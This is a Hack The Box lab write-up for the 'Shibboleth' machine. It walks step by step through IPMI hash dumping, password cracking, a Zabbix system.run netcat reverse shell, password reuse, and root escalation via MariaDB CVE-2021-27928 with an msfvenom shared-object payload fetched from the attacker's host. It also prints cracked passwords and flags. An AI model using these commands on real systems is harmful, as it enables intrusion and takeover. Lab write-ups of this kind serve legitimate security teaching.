
# Shibboleth --- Hack The Box Writeup
![](images/1.png)
**Machine:** Shibboleth\
**Target IP:** `10.129.6.247`\
**Target hostname:** `shibboleth.htb`\
**Platform:** Hack The Box\
**Difficulty:** Medium\
**OS:** Ubuntu 20.04.1 LTS

> All attacker terminal prompts below preserve the original username and
> hostname: `iamwhoiam@stp369`. The target IP is kept as `10.129.6.247`.

------------------------------------------------------------------------

## 1. Initial Enumeration

Started with an Nmap service and default-script scan.

``` bash
┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $nmap -sC -sV -T4 10.129.6.247
```
![](images/2.png)
Relevant output:

``` text
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.41
|_http-title: Did not follow redirect to http://shibboleth.htb/
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: Host: shibboleth.htb
```

The web server redirected to `shibboleth.htb`, so I added the hostname
to `/etc/hosts`.

``` bash

┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $echo "10.129.6.247 shibboleth.htb" | sudo tee /etc/hosts
```
![](images/4.png)

## 2. Web Directory Enumeration

Used FFUF to discover accessible directories and files.

``` bash
┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $ffuf -u http://shibboleth.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt
```
![](images/6.png)
Interesting results:

``` text
.htpasswd       [Status: 403]
.hta            [Status: 403]
.htaccess       [Status: 403]
assets          [Status: 301]
forms           [Status: 301]
index.html      [Status: 200]
server-status   [Status: 403]
```

The `assets` and `forms` paths returned redirects. The default page was
`index.html`.
![](images/5.png)
## 3. Subdomain Enumeration

Used a Host header fuzzing technique to look for virtual
hosts/subdomains.

``` bash
┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $ffuf -u http://shibboleth.htb \
-H 'Host: FUZZ.shibboleth.htb' \
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
-fw 18
```
![](images/7.png)

Discovered names:

``` text
zabbix       [Status: 200, Size: 3686, Words: 192]
monitor      [Status: 200, Size: 3686, Words: 192]
monitoring   [Status: 200, Size: 3686, Words: 192]
```

Added the discovered hostnames to `/etc/hosts`.


``` bash
┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $echo '10.129.6.247 monitor.shibboleth.htb monitoring.shibboleth.htb zabbix.shibboleth.htb' | sudo tee -a /etc/hosts
```
![](images/8.png)
The Zabbix service was then accessible through the discovered virtual
host.

![](images/9.png)
## 4. UDP Enumeration --- IPMI

A UDP scan was performed because the TCP scan did not reveal the full
attack surface.

``` bash
┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $sudo nmap -sU -sV -sC --top-ports 1000 -T4 10.129.6.247
```
![](images/10.png)

Relevant output:

``` text
PORT      STATE         SERVICE  VERSION
623/udp   open          asf-rmcp
16918/udp open|filtered unknown
...
```

UDP port `623` is commonly used by IPMI (Intelligent Platform Management
Interface). This was the lead for the next enumeration step.

## 5. Extracting the IPMI Hash

Started Metasploit and used its IPMI hash-dumping auxiliary module.
![](images/11.png)
![](images/12.png)
``` text
msfconsole

[msf] >> use auxiliary/scanner/ipmi/ipmi_dumphashes
[msf] auxiliary(scanner/ipmi/ipmi_dumphashes) >> set RHOST 10.129.6.247
[msf] auxiliary(scanner/ipmi/ipmi_dumphashes) >> run
```

The module returned an Administrator hash:
![](images/13.png)

``` text
[+] 10.129.6.247:623 - IPMI - Hash found:
Administrator:1f179d9982010000f78e16c1d0e05b00b9d2d95debb00d48a2efb2db5f47fcd54c6a67503f3d657ea123456789abcdefa123456789abcdef140d41646d696e6973747261746f72:a779d9f0da7f7a85dae002c326b045d2a5614712
```

The extracted hash was cracked with Hashcat (mode `7300`, IPMI2 RAKP
HMAC-SHA1). The recovered password was:
![](images/14.png)
``` text
ilovepumkinpie1
```
![](images/15.png)
## 6. Getting a Shell Through Zabbix
![](images/16.png)
The Zabbix agent's `system.run` functionality was used to execute a
command and obtain a reverse shell.

The command configured in the Zabbix item was:
![](images/17.png)
``` text
system.run["rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.10.15.125 369 >/tmp/f &",nowait]
```
![](images/18.png)

On the attacker machine, started a Netcat listener:
![](images/19.png)
``` bash
┌─[iamwhoiam@stp369]─[~/HTB/Shibboleth]
└──╼ $sudo nc -lvnp 369
```

A connection arrived from the target. Confirmed the shell user:

``` text
$ whoami
zabbix
```

This provided an initial shell as `zabbix`.

## 7. Lateral Movement to `ipmi-svc`

From the `zabbix` shell, switched to the `ipmi-svc` account using the
password recovered from the IPMI hash:

``` bash
su ipmi-svc
```

Password:

``` text
ilovepumkinpie1
```

Verified the account:

``` bash
whoami
ipmi-svc
```

Located and read the user flag:
![](images/20.png)
``` bash
cd /home/ipmi-svc
ls
cat user.txt
```

**User flag:**

``` text
1a95d9c6bed80e4c45e031f1f091c81c
```

## 8. Privilege Enumeration with LinPEAS

Downloaded `linpeas.sh` from the attacker machine. On the attacker
machine, the file was served over HTTP:
![](images/21.png)
``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $python3 -m http.server
```

From the target shell:
![](images/22.png)
``` bash
wget http://10.10.15.125:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

LinPEAS identified the target system details:

``` text
OS: Ubuntu 20.04.1 LTS
Kernel: Linux 5.4.0-89-generic
User: ipmi-svc
Hostname: shibboleth
```

It also showed that MariaDB was running as a root-owned process. The
Zabbix server configuration was readable by the `ipmi-svc` group, which
exposed the database credentials.

``` bash
cat /etc/zabbix/zabbix_server.conf | grep -C 2 -i "password"
```

Relevant configuration:

``` text
DBUser=zabbix
DBPassword=bloooarskybluh
```

## 9. MariaDB Privilege Escalation --- CVE-2021-27928
![](images/24.png)
Checked the installed MariaDB version:

``` bash
mysql -V
```

Output:

``` text
mysql  Ver 15.1 Distrib 10.3.25-MariaDB, for debian-linux-gnu (x86_64)
```

Created a shared-object reverse-shell payload on the attacker machine
using `msfvenom`:

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.15.125 LPORT=3369 -f elf-so -o CVE-2021-27928.so
```
![](images/25.png)
Started a Python HTTP server in the directory containing the shared
object:

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $python3 -m http.server
```

On the target, downloaded the payload into `/tmp`:

``` bash
wget http://10.10.15.125:8000/CVE-2021-27928.so
```
![](images/26.png)
Then used the Zabbix database credentials to set the MariaDB
`wsrep_provider` variable to the shared object:

``` bash
mysql -u zabbix -p -h localhost -e 'SET GLOBAL wsrep_provider="/tmp/CVE-2021-27928.so";'
```
![](images/27.png)
When prompted, entered:

``` text
bloooarskybluh
```

The MySQL client reported:

``` text
ERROR 2013 (HY000) at line 1: Lost connection to MySQL server during query
```

## 10. Root Shell

Started a Netcat listener on the attacker machine:

``` bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $nc -lvnp 3369
```
![](images/28.png)
The target connected back. Verified the privileges:

``` bash
whoami
root
```

Read the root flag:
![](images/29.png)
``` bash
cat /root/root.txt
```

**Root flag:**

``` text
195767c27bdf66344c7253822de85908
```
![](images/30.png)
------------------------------------------------------------------------

## Attack Path Summary

``` text
Nmap enumeration
      |
      v
HTTP service and virtual-host discovery
      |
      v
UDP 623 — IPMI
      |
      v
IPMI hash extraction with Metasploit
      |
      v
Hashcat password recovery
      |
      v
Zabbix system.run — initial shell as zabbix
      |
      v
Password reuse — ipmi-svc
      |
      v
Read user.txt
      |
      v
LinPEAS and Zabbix database configuration
      |
      v
MariaDB 10.3.25 — CVE-2021-27928
      |
      v
Root shell
      |
      v
Read root.txt
```

## Key Takeaways

-   Virtual-host enumeration can reveal applications that are not
    visible from the main website.
-   UDP scanning is important when services such as IPMI may be exposed.
-   IPMI RAKP hashes can be captured and tested offline.
-   Password reuse can provide a route from one service account to
    another local account.
-   Configuration files may expose database credentials and help
    identify privilege-escalation paths.
-   Always verify the final privilege level with `whoami` and read the
    relevant flag file to confirm completion.
